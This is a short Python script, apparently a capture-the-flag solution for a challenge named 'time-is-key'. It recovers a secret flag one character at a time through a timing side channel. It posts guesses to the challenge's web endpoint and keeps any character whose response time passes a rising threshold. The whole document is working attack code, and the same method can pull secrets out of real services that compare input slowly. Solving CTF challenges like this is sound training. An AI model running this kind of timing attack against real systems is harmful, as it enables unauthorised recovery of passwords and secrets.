import requests
import string

url = 'http://time-is-key.challs.olicyber.it/index.php'
flag = ""
chars = string.printable
s = requests.Session()

for i in range(6):
    for char in chars:
        guess = flag + char + "-" * (5 - i)
        
        response = s.post(url, data={'flag': guess})
        elapsed = response.elapsed.total_seconds()
        
        print(f"Trying: {guess} | Time: {elapsed:.2f}s")
        
        # Each matched character adds 1 second, so the threshold increases by 1 each position
        if elapsed > (i + 1):
            flag += char
            print(f"[+] Found character {i+1}: {flag}")
            break

print(f"\nFinal Flag: {flag}")
